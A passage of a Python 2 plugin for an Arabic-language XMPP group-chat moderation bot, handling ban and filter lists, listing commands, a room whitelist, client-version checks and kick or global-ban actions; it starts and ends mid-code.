            write_file(GBANJID_FILEX, str(GBANJID))
            reply(t, s, s[2]+' : '+XMSG9)
           else: reply(t, s, s[2]+' : '+XMSG10)		 
          else: reply(t, s, s[2]+' : '+XMSG1)   
         else: reply(t, s, s[2]+' : '+XMSG2)
        else: reply(t, s, s[2]+' : '+Xacl[30])    
       else: reply(t, s, s[2]+' : '+Xacl[29])                               
      except: reply(t, s, s[2]+' : '+XMSG5)
      return
     else: reply(t, s, s[2]+' : '+XMSG12)	
    if sp[0] ==Xacl[6] and sp[1] ==Xacl[24]:   
     if Wacc == "100": 	
      try:
       if ":" in p:
        if " *" in p:
         xp = sp[3]                                    
         if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
          if "#" in p:                                                           
           if xp in Gsmart:
            del Gsmart[xp]                                                                            
            write_file(Gsmart_FILE, str(Gsmart))
            reply(t, s, s[2]+' : '+XMSG9)
           else: reply(t, s, s[2]+' : '+XMSG10)
          else: reply(t, s, s[2]+' : '+XMSG1)
         elif "قول".decode('utf-8') in p.split("* ",1)[1]:
          if "#" in p:                                                          
           if xp in Gmsgx:
            del Gmsgx[xp]                                                                            
            write_file(Gmsgx_FILE, str(Gmsgx))
            reply(t, s, s[2]+' : '+XMSG9)
           else: reply(t, s, s[2]+' : '+XMSG10)
          else: reply(t, s, s[2]+' : '+XMSG1)                                                                
         else: reply(t, s, s[2]+' : '+Xacl[33])                              
        else: reply(t, s, s[2]+' : '+Xacl[30])    
       else: reply(t, s, s[2]+' : '+Xacl[29])                               
      except: reply(t, s, s[2]+' : '+XMSG5)
     else: reply(t, s, s[2]+' : '+XMSG12)		  
    if sp[0] ==Xacl[6] and sp[1] ==Xacl[23]:    
     if Wacc == "100": 	
      try:
       if ":" in p:
        if " *" in p:
         xp = sp[3]                                
         if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
          if "#" in p: 
           if xp in GBADNICK:
            del GBADNICK[xp]                                                                               
            write_file(GBADNICK_FILE, str(GBADNICK))
            reply(t, s, s[2]+' : '+XMSG9)
           else: reply(t, s, s[2]+' : '+XMSG10)		 
          else: reply(t, s, s[2]+' : '+XMSG1)   
         else: reply(t, s, s[2]+' : '+XMSG2)
        else: reply(t, s, s[2]+' : '+Xacl[30])    
       else: reply(t, s, s[2]+' : '+Xacl[29])                               
      except: reply(t, s, s[2]+' : '+XMSG5)
      return  
     else: reply(t, s, s[2]+' : '+XMSG12)		  
    if sp[0] ==Xacl[6] and sp[1] ==Xacl[22]:  
     if Wacc == "100": 	
      try:
       if ":" in p:
        if " *" in p:
         xp = sp[3]                                
         if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
          if "#" in p: 
           if xp in GBANST:
            del GBANST[xp]                                                                               
            write_file(GSTATUSBAD, str(GBANST))
            reply(t, s, s[2]+' : '+XMSG9)
           else: reply(t, s, s[2]+' : '+XMSG10)		 
          else: reply(t, s, s[2]+' : '+XMSG1)   
         else: reply(t, s, s[2]+' : '+XMSG2)
        else: reply(t, s, s[2]+' : '+Xacl[30])    
       else: reply(t, s, s[2]+' : '+Xacl[29])                               
      except: reply(t, s, s[2]+' : '+XMSG5)
      return
     else: reply(t, s, s[2]+' : '+XMSG12)	  
    if sp[0] ==Xacl[6] and Xacl[17] not in p and Xacl[18] not in p and Xacl[19] not in p and Xacl[20] not in p and Xacl[21] not in p and Xacl[22] not in p and Xacl[23] not in p and Xacl[24] not in p and Xacl[25] not in p:  
     reply(t, s, s[2]+' : '+Xacl[69])                        	 
   except: reply(t, s, s[2]+' : '+Xacl[69])                       

   try:
    if Xacl[3] in p and Xacl[13] in p.split("show "):
     rep=''
     for x in smart[s[1]].keys():
      rep+="رسالة : "+x+' *  '
      for c in smart[s[1]][x].keys():
       rep+=c+" # "
       for i in smart[s[1]][x][c].keys():
        rep+=i+"\n"
     for x in msgx[s[1]].keys():
      rep+="رسالة : "+x+' *  '
      for c in msgx[s[1]][x].keys():
       rep+=c+" # "
       for i in msgx[s[1]][x][c].keys():
        rep+=i+"\n"                                                          
     if len(rep):		
      reply(t, s, s[2]+' : '+"\n"+rep)
     else: reply(t, s, s[2]+' : '+XMSG11)	
    if Xacl[3] in p and Xacl[8] in p.split("show "):
     rep=''
     for x in BANOS[s[1]].keys():
      rep+="نسخة : "+x+' *  '
      for c in BANOS[s[1]][x].keys():
       rep+=c+" # "
       for i in BANOS[s[1]][x][c].keys():
        rep+=i+"\n"
     if len(rep):		
      reply(t, s, s[2]+' : '+"\n"+rep)
     else: reply(t, s, s[2]+' : '+XMSG11)
    if Xacl[3] in p and Xacl_1[0] in p.split("show "):
     rep=''
     for x in BANOS_2[s[1]].keys():
      rep+="نسخة : "+x+' *  '
      for c in BANOS_2[s[1]][x].keys():
       rep+=c+" # "
       for i in BANOS_2[s[1]][x][c].keys():
        rep+=i+"\n"
     if len(rep):		
      reply(t, s, s[2]+' : '+"\n"+rep)
     else: reply(t, s, s[2]+' : '+XMSG11)	 
    if Xacl[3] in p and Xacl[16] in p.split("show "):
     rep=''
     for x in BADall[s[1]].keys():
      rep+="شاملة : "+x+' *  '
      for c in BADall[s[1]][x].keys():
       rep+=c+" # "
       for i in BADall[s[1]][x][c].keys():
        rep+=i+"\n"
     if len(rep):		
      reply(t, s, s[2]+' : '+"\n"+rep)
     else: reply(t, s, s[2]+' : '+XMSG11)     
    if Xacl[3] in p and Xacl[15] in p.split("show "):
     rep1=''
     for x in ROLEX[s[1]].keys():
      rep1+="رتبة : "+x+' *  '
      for c in ROLEX[s[1]][x].keys():
       if "فصل".decode('utf8') in c or "طرد".decode('utf8') in c:
        rep1+=c+" # "
       else:
        rep1+=c+" | "  
       for i in ROLEX[s[1]][x][c].keys():
        rep1+=i+"\n"   
     if len(rep1):		
      reply(t, s, s[2]+' : '+"\n"+rep1)
     else: reply(t, s, s[2]+' : '+XMSG11)	
                                
    if Xacl[3] in p and Xacl[9] in p.split("show "):
     rep=''
     for x in BANCAPS[s[1]].keys():
      rep+="كابس : "+x+' *  '
      for c in BANCAPS[s[1]][x].keys():
       rep+=c+" # "
       for i in BANCAPS[s[1]][x][c].keys():
        rep+=i+"\n"             
     if len(rep):		
      reply(t, s, s[2]+' : '+"\n"+rep)
     else: reply(t, s, s[2]+' : '+XMSG11)	
    if Xacl[3] in p and Xacl[7] in p.split("show "):
     rep=''
     for x in BANRES[s[1]].keys():
      rep+="ريسورس : "+x+' *  '
      for c in BANRES[s[1]][x].keys():
       rep+=c+" # "
       for i in BANRES[s[1]][x][c].keys():
        rep+=i+"\n"             
     if len(rep):		
      reply(t, s, s[2]+' : '+"\n"+rep)
     else: reply(t, s, s[2]+' : '+XMSG11)	
    if Xacl[3] in p and Xacl[10] in p.split("show "):
     rep=''
     for x in BANDO[s[1]].keys():
      rep+="سيرفر : "+x+' *  '
      for c in BANDO[s[1]][x].keys():
       rep+=c+" # "
       for i in BANDO[s[1]][x][c].keys():
        rep+=i+"\n"             
     if len(rep):		
      reply(t, s, s[2]+' : '+"\n"+rep)
     else: reply(t, s, s[2]+' : '+XMSG11)	
    if Xacl[3] in p and Xacl[11] in p.split("show "):
     rep=''
     for x in BANJID[s[1]].keys():
      rep+="حساب : "+x+' *  '
      for c in BANJID[s[1]][x].keys():
       rep+=c+" # "
       for i in BANJID[s[1]][x][c].keys():
        rep+=i+"\n"             
     if len(rep):		
      reply(t, s, s[2]+' : '+"\n"+rep)
     else: reply(t, s, s[2]+' : '+XMSG11)	
    if Xacl[3] in p and Xacl[12] in p.split("show "):
     rep=''
     for x in BANST[s[1]].keys():
      rep+="حالة : "+x+' *  '
      for c in BANST[s[1]][x].keys():
       rep+=c+" # "
       for i in BANST[s[1]][x][c].keys():
        rep+=i+"\n"             
     if len(rep):		
      reply(t, s, s[2]+' : '+"\n"+rep)
     else: reply(t, s, s[2]+' : '+XMSG11)	
    if Xacl[3] in p and Xacl[14] in p.split("show "):
     rep=''
     for x in BADNICK[s[1]].keys():
      rep+="لقب : "+x+' *  '
      for c in BADNICK[s[1]][x].keys():
       rep+=c+" # "
       for i in BADNICK[s[1]][x][c].keys():
        rep+=i+"\n"             
     if len(rep):		
      reply(t, s, s[2]+' : '+"\n"+rep)
     else: reply(t, s, s[2]+' : '+XMSG11)	
    if Xacl[3] in p and Xacl[16] not in p and Xacl[8] not in p and Xacl[7] not in p and Xacl[13] not in p and Xacl[10] not in p and Xacl[9] not in p and Xacl[11] not in p and Xacl[12] not in p and Xacl[14] not in p and Xacl[15] not in p and Xacl[4] not in p and Xacl_1[0] not in p:
     rep=''
     for x in smart[s[1]].keys():
      rep+="رسالة : "+x+' *  '
      for c in smart[s[1]][x].keys():
       rep+=c+" # "
       for i in smart[s[1]][x][c].keys():
        rep+=i+"\n"
     for x in msgx[s[1]].keys():
      rep+="رسالة : "+x+' *  '
      for c in msgx[s[1]][x].keys():
       rep+=c+" # "
       for i in msgx[s[1]][x][c].keys():
        rep+=i+"\n"                                                          
     for x in BANOS[s[1]].keys():
      rep+="نسخة : "+x+' *  '
      for c in BANOS[s[1]][x].keys():
       rep+=c+" # "
       for i in BANOS[s[1]][x][c].keys():
        rep+=i+"\n"   
     for x in BANOS_2[s[1]].keys():
      rep+="نسخة : "+x+' *  '
      for c in BANOS_2[s[1]][x].keys():
       rep+=c+" # "
       for i in BANOS_2[s[1]][x][c].keys():
        rep+=i+"\n"   		
     for x in BANCAPS[s[1]].keys():
      rep+="كابس : "+x+' *  '
      for c in BANCAPS[s[1]][x].keys():
       rep+=c+" #"
       for i in BANCAPS[s[1]][x][c].keys():
        rep+=i+"\n"             
     for x in BANRES[s[1]].keys():
      rep+="ريسورس : "+x+' *  '
      for c in BANRES[s[1]][x].keys():
       rep+=c+" # "
       for i in BANRES[s[1]][x][c].keys():
        rep+=i+"\n"             
     for x in BANDO[s[1]].keys():
      rep+="سيرفر : "+x+' *  '
      for c in BANDO[s[1]][x].keys():
       rep+=c+" # "
       for i in BANDO[s[1]][x][c].keys():
        rep+=i+"\n"             
     for x in BANJID[s[1]].keys():
      rep+="حساب : "+x+' *  '
      for c in BANJID[s[1]][x].keys():
       rep+=c+" # "
       for i in BANJID[s[1]][x][c].keys():
        rep+=i+"\n"             
     for x in BANST[s[1]].keys():
      rep+="حالة : "+x+' *  '
      for c in BANST[s[1]][x].keys():
       rep+=c+" # "
       for i in BANST[s[1]][x][c].keys():
        rep+=i+"\n"             
     for x in BADNICK[s[1]].keys():
      rep+="لقب : "+x+' *  '
      for c in BADNICK[s[1]][x].keys():
       rep+=c+" # "
       for i in BADNICK[s[1]][x][c].keys():
        rep+=i+"\n"
     for x in BADall[s[1]].keys():
      rep+="شاملة : "+x+' *  '
      for c in BADall[s[1]][x].keys():
       rep+=c+" # "
       for i in BADall[s[1]][x][c].keys():
        rep+=i+"\n"        
     for x in ROLEX[s[1]].keys():
      rep+="رتبة : "+x+' *  '
      for c in ROLEX[s[1]][x].keys():
       if "فصل".decode('utf8') in c or "طرد".decode('utf8') in c:
        rep+=c+" # "
       else:
        rep+=c+" | "  
       for i in ROLEX[s[1]][x][c].keys():
        rep+=i+"\n"                                                          
     if len(rep):		
      reply(t, s, s[2]+' : '+"\n"+rep)
     else: reply(t, s, s[2]+' : '+XMSG11)	 
    if Xacl[4] in p and Xacl[16] not in p and Xacl[8] not in p and Xacl[7] not in p and Xacl[13] not in p and Xacl[10] not in p and Xacl[9] not in p and Xacl[11] not in p and Xacl[12] not in p and Xacl[14] not in p:
     if Wacc == "100":	
      rep=''
      for x in Gsmart:
       rep+="رسالة-عامة : "+x+' *  '
       for c in Gsmart[x].keys():
        rep+=c+" # "
        for i in Gsmart[x][c].keys():
         rep+=i+"\n"
      for x in Gmsgx:
       rep+="رسالة-عامة : "+x+' *  '
       for c in Gmsgx[x].keys():
        rep+=c+" # "
        for i in Gmsgx[x][c].keys():
         rep+=i+"\n"                                                          
      for x in GBANOS:
       rep+="نسخة-عامة : "+x+' *  '
       for c in GBANOS[x].keys():
        rep+=c+" # "
        for i in GBANOS[x][c].keys():
         rep+=i+"\n"
      for x in GBADall:
       rep+="شاملة-عامة : "+x+' *  '
       for c in GBADall[x].keys():
        rep+=c+" # "
        for i in GBADall[x][c].keys():
         rep+=i+"\n"          
      for x in GBANCAPS:
       rep+="كابس-عام : "+x+' *  '
       for c in GBANCAPS[x].keys():
        rep+=c+" # "
        for i in GBANCAPS[x][c].keys():
         rep+=i+"\n"             
      for x in GBANRES:
       rep+="ريسورس-عام : "+x+' *  '
       for c in GBANRES[x].keys():
        rep+=c+" # "
        for i in GBANRES[x][c].keys():
         rep+=i+"\n"             
      for x in GBANDO:
       rep+="سيرفر-عام : "+x+' *  '
       for c in GBANDO[x].keys():
        rep+=c+" # "
        for i in GBANDO[x][c].keys():
         rep+=i+"\n"             
      for x in GBANJID:
       rep+="حساب-عام : "+x+' *  '
       for c in GBANJID[x].keys():
        rep+=c+" # "
        for i in GBANJID[x][c].keys():
         rep+=i+"\n"             
      for x in GBANST:
       rep+="حالة-عامة : "+x+' *  '
       for c in GBANST[x].keys():
        rep+=c+" # "
        for i in GBANST[x][c].keys():
         rep+=i+"\n"             
      for x in GBADNICK:
       rep+="لقب-عام : "+x+' *  '
       for c in GBADNICK[x].keys():
        rep+=c+" # "
        for i in GBADNICK[x][c].keys():
         rep+=i+"\n"                                                        
      if len(rep):		
       reply(t, s, s[2]+' : '+"\n"+rep)
      else: reply(t, s, s[2]+' : '+XMSG11)	
     else: reply(t, s, s[2]+' : '+XMSG12)	  
    if Xacl[4] in p and Xacl[24] in p.split("show_global "):
     if Wacc == "100":	
      rep=''
      for x in Gsmart:
       rep+="رسالة-عامة : "+x+' *  '
       for c in Gsmart[x].keys():
        rep+=c+" # "
        for i in Gsmart[x][c].keys():
         rep+=i+"\n"
      for x in Gmsgx:
       rep+="رسالة-عامة : "+x+' *  '
       for c in Gmsgx[x].keys():
        rep+=c+" # "
        for i in Gmsgx[x][c].keys():
         rep+=i+"\n"                                                          
      if len(rep):		
       reply(t, s, s[2]+' : '+"\n"+rep)
      else: reply(t, s, s[2]+' : '+XMSG11)	
     else: reply(t, s, s[2]+' : '+XMSG12)	  
    if Xacl[4] in p and Xacl[17] in p.split("show_global "):
     if Wacc == "100":	
      rep=''
      for x in GBANOS:
       rep+="نسخة-عامة : "+x+' *  '
       for c in GBANOS[x].keys():
        rep+=c+" # "
        for i in GBANOS[x][c].keys():
         rep+=i+"\n"    
      if len(rep):		
       reply(t, s, s[2]+' : '+"\n"+rep)
      else: reply(t, s, s[2]+' : '+XMSG11)	
     else: reply(t, s, s[2]+' : '+XMSG12)	  
    if Xacl[4] in p and Xacl[20] in p.split("show_global "):
     if Wacc == "100":	
      rep=''
      for x in GBANCAPS:
       rep+="كابس-عام : "+x+' *  '
       for c in GBANCAPS[x].keys():
        rep+=c+" # "
        for i in GBANCAPS[x][c].keys():
         rep+=i+"\n"              
      if len(rep):		
       reply(t, s, s[2]+' : '+"\n"+rep)
      else: reply(t, s, s[2]+' : '+XMSG11)
     else: reply(t, s, s[2]+' : '+XMSG12)
    if Xacl[4] in p and Xacl[25] in p.split("show_global "):
     if Wacc == "100":	
      rep=''
      for x in GBADall:
       rep+="شاملة-عامة : "+x+' *  '
       for c in GBADall[x].keys():
        rep+=c+" # "
        for i in GBADall[x][c].keys():
         rep+=i+"\n"              
      if len(rep):		
       reply(t, s, s[2]+' : '+"\n"+rep)
      else: reply(t, s, s[2]+' : '+XMSG11)
     else: reply(t, s, s[2]+' : '+XMSG12)     
    if Xacl[4] in p and Xacl[18] in p.split("show_global "):
     if Wacc == "100":	
      rep=''
      for x in GBANRES:
       rep+="ريسورس-عام : "+x+' *  '
       for c in GBANRES[x].keys():
        rep+=c+" # "
        for i in GBANRES[x][c].keys():
         rep+=i+"\n"             
      if len(rep):		
       reply(t, s, s[2]+' : '+"\n"+rep)
      else: reply(t, s, s[2]+' : '+XMSG11)	
     else: reply(t, s, s[2]+' : '+XMSG12)	  
    if Xacl[4] in p and Xacl[19] in p.split("show_global "):
     if Wacc == "100":	
      rep=''
      for x in GBANDO:
       rep+="سيرفر-عام : "+x+' *  '
       for c in GBANDO[x].keys():
        rep+=c+" # "
        for i in GBANDO[x][c].keys():
         rep+=i+"\n"             
      if len(rep):		
       reply(t, s, s[2]+' : '+"\n"+rep)
      else: reply(t, s, s[2]+' : '+XMSG11)	
     else: reply(t, s, s[2]+' : '+XMSG12)	  
    if Xacl[4] in p and Xacl[21] in p.split("show_global "):
     if Wacc == "100":	
      rep=''
      for x in GBANJID:
       rep+="حساب-عام : "+x+' *  '
       for c in GBANJID[x].keys():
        rep+=c+" # "
        for i in GBANJID[x][c].keys():
         rep+=i+"\n"              
      if len(rep):		
       reply(t, s, s[2]+' : '+"\n"+rep)
      else: reply(t, s, s[2]+' : '+XMSG11)	
     else: reply(t, s, s[2]+' : '+XMSG12)	  
    if Xacl[4] in p and Xacl[22] in p.split("show_global "):
     if Wacc == "100":	
      rep=''
      for x in GBANST:
       rep+="حالة-عامة : "+x+' *  '
       for c in GBANST[x].keys():
        rep+=c+" # "
        for i in GBANST[x][c].keys():
         rep+=i+"\n"            
      if len(rep):		
       reply(t, s, s[2]+' : '+"\n"+rep)
      else: reply(t, s, s[2]+' : '+XMSG11)	
     else: reply(t, s, s[2]+' : '+XMSG12)	  
    if Xacl[4] in p and Xacl[23] in p.split("show_global "):
     if Wacc == "100":	
      rep=''
      for x in GBADNICK:
       rep+="لقب-عام : "+x+' *  '
       for c in GBADNICK[x].keys():
        rep+=c+" # "
        for i in GBADNICK[x][c].keys():
         rep+=i+"\n"              
      if len(rep):		
       reply(t, s, s[2]+' : '+"\n"+rep)
      else: reply(t, s, s[2]+' : '+XMSG11)	
     else: reply(t, s, s[2]+' : '+XMSG12)	  
   except: reply(t, s, s[2]+' : '+Xacl[76])
   
   
register(add_acl, Xacl[0], 30)
##ACl
######################################################
######################################################

def banos_join_melody11(type, source, parameters,inmuc1):
  packet = IQ(CLIENTS[source[3]], 'get')
  q = packet.addElement('query', 'jabber:iq:version')
  packet.addCallback(version_result_banos_melody, source[1], inmuc1  , source[3])
  reactor.callFromThread(packet.send, source[1]+'/'+inmuc1  )  
  if inmuc1 in BADall[source[1]].keys():
    filter_melody14(source, inmuc1, 'role', 'none')
  if inmuc1 in GBADall:
    filter_melody14(source, inmuc1, 'role', 'none')	
def filter_melody14(s, reason, moder,order):
    jid = get_true_jid(s)
    packet = IQ(CLIENTS[s[3]], 'set')
    query = packet.addElement('query', 'http://jabber.org/protocol/muc#admin')
    i = query.addElement('item')
    i['nick'] = reason
    i[moder] = order
    i.addElement('reason').addContent(' ')
    reactor.callFromThread(packet.send, s[1]) 
def room_access(cljid, g, user):

        jid_nick = 'jid'
        rol_affl = 'affiliation'
        set_to = 'outcast'
        packet = IQ(CLIENTS[cljid], 'set')
        query = packet.addElement('query', 'http://jabber.org/protocol/muc#admin')
        i = query.addElement('item')
        i[jid_nick] = user
        i[rol_affl] = set_to
        i.addElement('reason').addContent(XFiltMSG[67])
        reactor.callFromThread(packet.send, g)


#######################################

def users_1(g, n, r, afl, cljid):
 if not g in White or not White[g].keys():
  return
 if "on" in White[g].keys():
  file='rooms-data/'+g+'/users.py'
  if check_file(g,'users.py'):
   try:
    uslog = eval(read_file(file))
   except: write_file(file, "{}", 0) 
  else: print 'Error create or read users file'
  jid = get_true_jidd(g+'/'+n)
  if jid not in uslog:  
   uslog[jid] = {}
   write_file(file, str(uslog))	

register_join_handler(users_1)    

def add_White(t, s, p):
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in White:
                White[s[1]]={}
        if p not in ["تفعيل".decode('utf8'),"تعطيل".decode('utf8')]:
                reply(t, s, s[2]+' : '+XWhite[0])	
        if p == "تفعيل".decode('utf8') and "تفعيل".decode('utf8') in White[s[1]].keys():	    
                reply(t, s, s[2]+' : '+XWhite[1])					
        if p == "تفعيل".decode('utf8') and "تفعيل".decode('utf8') not in White[s[1]].keys():	
                White[s[1]]["تفعيل".decode('utf8')]={}
                reply(t, s, s[2]+' : '+XWhite[2])
                write_file(White_FILE, str(White))   	
        if p == "تعطيل".decode('utf8') and "تفعيل".decode('utf8') not in White[s[1]].keys():
                reply(t, s, s[2]+' : '+XWhite[3])	
        if p == "تعطيل".decode('utf8') and "تفعيل".decode('utf8') in White[s[1]].keys():					
                del White[s[1]]		
                reply(t, s, s[2]+' : '+XWhite[4])
                write_file(White_FILE, str(White))	
def remove_White(t, s, p):
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in Black1:
                Black1[s[1]]={}
        if p not in ["تفعيل".decode('utf8'),"تعطيل".decode('utf8')]:
                reply(t, s, s[2]+' : '+XWhite[5])
        if p == "تفعيل".decode('utf8') and "تفعيل".decode('utf8') in Black1[s[1]].keys():	    
                reply(t, s, s[2]+' : '+XWhite[6])					
        if p == "تفعيل".decode('utf8') and "تفعيل".decode('utf8') not in Black1[s[1]].keys():	
                Black1[s[1]]["تفعيل".decode('utf8')]={}
                reply(t, s, s[2]+' : '+XWhite[7])
                write_file(Black1_FILE, str(Black1))   	
        if p == "تعطيل".decode('utf8') and "تفعيل".decode('utf8') not in Black1[s[1]].keys():
                reply(t, s, s[2]+' : '+XWhite[8])	
        if p == "تعطيل".decode('utf8') and "تفعيل".decode('utf8') in Black1[s[1]].keys():					
                del Black1[s[1]]	
                reply(t, s, s[2]+' : '+XWhite[9])
                write_file(Black1_FILE, str(Black1))
					
register(add_White, XFilter[53], 30)
register(remove_White, XFilter[54], 30)
#القايمة البيضاء
######################################################
######################################################
#############
def VERSHOWR_join(g, n, r, afl, cljid):
        global VERSHOWR
        global VERSHOW_LIMIT
        if not g in VERSHOWR:
                VERSHOWR[g]={}
        if n == get_bot_nick(g):
                return
        if not g in VERSHOW_LIMIT.keys():
                VERSHOW_LIMIT[g]={'t':time.time(),'n':1}
        else:
                if time.time() - VERSHOW_LIMIT[g]['t']<3:
                        VERSHOW_LIMIT[g]['n']+=1
                        VERSHOW_LIMIT[g]['t']= time.time()
                        if VERSHOW_LIMIT[g]['n']>3:
                                return
                else:
                        VERSHOW_LIMIT[g]['t'] = time.time()
                        VERSHOW_LIMIT[g]['n'] = 1
        packet = IQ(CLIENTS[cljid], 'get')
        q = packet.addElement('query', 'jabber:iq:version')
        packet.addCallback(version_result_VERSHOWR, g, n, cljid)
        reactor.callFromThread(packet.send, g+'/'+n)

def version_result_VERSHOWR(g, n, cljid, x):
        file='rooms-data/'+g+'/Details.py'
        if check_file(g,'Details.py'):
                        try:
                                uslog = eval(read_file(file))
                        except: write_file(file, "{}", 0)                      
        try:
                if x['type'] == 'error':
                    pass
                else:
                    query = element2dict(x)['query']
                    r = element2dict(query)
                    name = str(r.get('name').children[0])
                    os = r.get('os').children[0]		
                    if "on" in VERSHOWR[g].keys():
                     if	not get_true_jidd(g+'/'+n) in uslog:				
                        msg(cljid, g, n + u":" + Xvershow[6] + name + " \\\ " + Xvershow[7] + os)
        except: pass             
			
        jid = get_true_jidd(g+'/'+n)
        nick = n
        if "no" not in DeTails:
                if not jid in uslog:
                        uslog[jid] = {}
                try:
                        if not os in uslog[jid]:
                                uslog[jid][os] = {}
                except: uslog[jid]["None."] = {}
                try:
                        if not n in uslog[jid][os]:
                                uslog[jid][os][n] = {}
                except: uslog[jid]["None."][n] = {}
		
                write_file(file, str(uslog))           

def add_VERSHOWR(t, s, p):
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in VERSHOWR:
                VERSHOWR[s[1]]={}
        if not "on" in VERSHOWR[s[1]].keys():
                VERSHOWR[s[1]]["on"]={}
                reply(t, s, s[2]+' : '+Xvershow[2])
                write_file(VERSHOWR_FILE, str(VERSHOWR))
                load_VERSHOWR()
        else:				
                reply(t, s, s[2]+' : '+Xvershow[4])						
def remove_VERSHOWR(t, s, p):
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in VERSHOWR:
                VERSHOWR[s[1]]={}
        if "on" in VERSHOWR[s[1]].keys():
                        del VERSHOWR[s[1]]["on"]
                        reply(t, s, s[2]+' : '+Xvershow[3])
                        write_file(VERSHOWR_FILE, str(VERSHOWR))
                        load_VERSHOWR()
        else:				
                reply(t, s, s[2]+' : '+Xvershow[5])				

def load_VERSHOWR():
        try:
                fp1 = file("plugins/BAN.py")
                exec fp1 in globals()
                fp1.close()
        except:
                raise
register_join_handler(VERSHOWR_join)						
register(add_VERSHOWR, Xvershow[0], 30)
register(remove_VERSHOWR, Xvershow[1], 30)
#اظهار النسخ
######################################################
######################################################
# كان هنا

def MUC_NEW1(t, s, p):
 if not p:	
   vis=[]
   non=[]   
   mem=[]   
   adm=[]  
   own=[]  
   foll=[]   
   for x in GROUPCHATS[s[1]].keys():
    afl=GROUPCHATS[s[1]][x]['afl']  
    role=GROUPCHATS[s[1]][x]['role'] 	
   muc=[]
   for x in GROUPCHATS[s[1]].keys():
    afl=GROUPCHATS[s[1]][x]['afl']     
    if afl=="owner" or afl=="admin" or "member" or "none" or "visitor":
     muc.append(x)
   if len(muc):	 
    msg(s[3],s[1], "\n هؤلاء الاشخاص كانوا متواجدين خلال 12 ساعة مضت : : \n | %s |"%(' | '.join(muc))) 	
   else: msg(s[3],s[1], X_MUC[7]) 	
   return 


def MUC_NEW(prs, cljid):

  try:
    jid = prs['from'].split('/')
    groupchat = jid[0]
    nick = prs['from'][len(groupchat)+1:]
    try:
                _x = [i for i in prs.children if (i.name=='x') and (i.uri == 'http://jabber.org/protocol/muc#user')][0]
                _item = [i for i in _x.children if i.name=='item'][0]
                try: afl = _item['affiliation']
                except: pass
                try: role = _item['role']
                except: pass
    except: pass	
    if groupchat in GROUPCHATS and nick in GROUPCHATS[groupchat]:
                GROUPCHATS[groupchat][nick]['role']=role     
                GROUPCHATS[groupchat][nick]['afl']=afl   				
  except: pass	                
register_presence_handler(MUC_NEW)
register(MUC_NEW1, X_MUC[0], 20)

######################################################
######################################################
# هنا
def handler_total_in_muc(type, source, parameters):
	groupchat=source[1]
	if GROUPCHATS.has_key(groupchat):
		inmuc=[]
		for x in GROUPCHATS[groupchat].keys():
			if GROUPCHATS[groupchat][x]['ishere']==1:
				inmuc.append(x)
		reply(type, source, u' \n اجمالي عدد المتواجدين بالروم الآن هو : '+str(len(inmuc))+u'\n اسماء الاشخاص المتواجدين بالروم الآن هي :\n'+u' \n '.join(inmuc))
	else:
		reply(type, source, u'*PARDON*')
		
		
register(handler_total_in_muc, X_MUC2[0], 20)

######################################################
######################################################
def Global(type, source, parameters):
        file = 'rooms-data/chatroom.py'
        db = eval(read_file(file))
        if not GROUPCHATS or not parameters:
                return
        if not db:
                return
        if parameters.count('@'):
                        jid = parameters
                        reply(type, source, source[2]+' : '+Xadmin[10])
        else:
                        jid = get_true_jid(source[1]+'/'+parameters.count('@'))
                        print(jid)
        for x in GROUPCHATS:
                ban1(source[3], x, Xadmin[12]+source[2], jid)
			
def ban1(cljid, groupchat, reason, par_two):
        jid_nick = "jid"
        aff_role = "affiliation"
        mode = "outcast"
        q = domish.Element(('jabber:client', 'iq'))
        q['type'] = 'set'
        q['id'] = str(random.randrange(1,999))
        q['to'] = groupchat
        query = q.addElement('query', 'http://jabber.org/protocol/muc#admin')
        i = query.addElement('item')
        i[aff_role] = mode
        i[jid_nick] = par_two
        i.addElement('reason').addContent(reason)
        reactor.callFromThread(dd, q, CLIENTS[cljid])
def rrr(cljid, groupchat, reason, par_two):
        jid_nick = "nick"
        aff_role = "role"
        mode = "participant"
        q = domish.Element(('jabber:client', 'iq'))
        q['type'] = 'set'
        q['id'] = str(random.randrange(1,999))
        q['to'] = groupchat
        query = q.addElement('query', 'http://jabber.org/protocol/muc#admin')
        i = query.addElement('item')
        i[aff_role] = mode
        i[jid_nick] = par_two
        i.addElement('reason').addContent(reason)
        reactor.callFromThread(dd, q, CLIENTS[cljid])		
def kick1(cljid, groupchat, reason, par_two):
        jid_nick = "nick"
        aff_role = "role"
        mode = "none"
        q = domish.Element(('jabber:client', 'iq'))
        q['type'] = 'set'
        q['id'] = str(random.randrange(1,999))
        q['to'] = groupchat
        query = q.addElement('query', 'http://jabber.org/protocol/muc#admin')
        i = query.addElement('item')
        i[aff_role] = mode
        i[jid_nick] = par_two
        i.addElement('reason').addContent(reason)
        reactor.callFromThread(dd, q, CLIENTS[cljid])
			
register(Global, Xadmin[12], 100)


######################################################
######################################################

def Globa2(type, source, parameters):
        file = 'rooms-data/chatroom.py'
        db = eval(read_file(file))
        if not GROUPCHATS or not parameters:
                return
        if not db:
                return
        if parameters.count('@'):
                        jid = parameters
                        reply(type, source, source[2]+' : '+Xadmin[10])
        else:
                        jid = get_true_jid(source[1]+'/'+parameters.count('@'))
                        print(jid)
        for x in GROUPCHATS:
                ban2(source[3], x, Xadmin[12]+source[2], jid)
			
def ban2(cljid, groupchat, reason, par_two):
        jid_nick = "jid"
        aff_role = "affiliation"
        mode = "none"
        q = domish.Element(('jabber:client', 'iq'))
        q['type'] = 'set'
        q['id'] = str(random.randrange(1,999))
        q['to'] = groupchat
        query = q.addElement('query', 'http://jabber.org/protocol/muc#admin')
        i = query.addElement('item')
        i[aff_role] = mode
        i[jid_nick] = par_two
        i.addElement('reason').addContent(reason)
        reactor.callFromThread(dd, q, CLIENTS[cljid])


	
register(Globa2, Xadmin[13], 100)
register(Globa2, Xadmin[14], 100)

######################################################
######################################################
# -*- coding: utf-8 -*-

def hnd_port_tel(t, s, p):
    if not p or not p.count(' '):
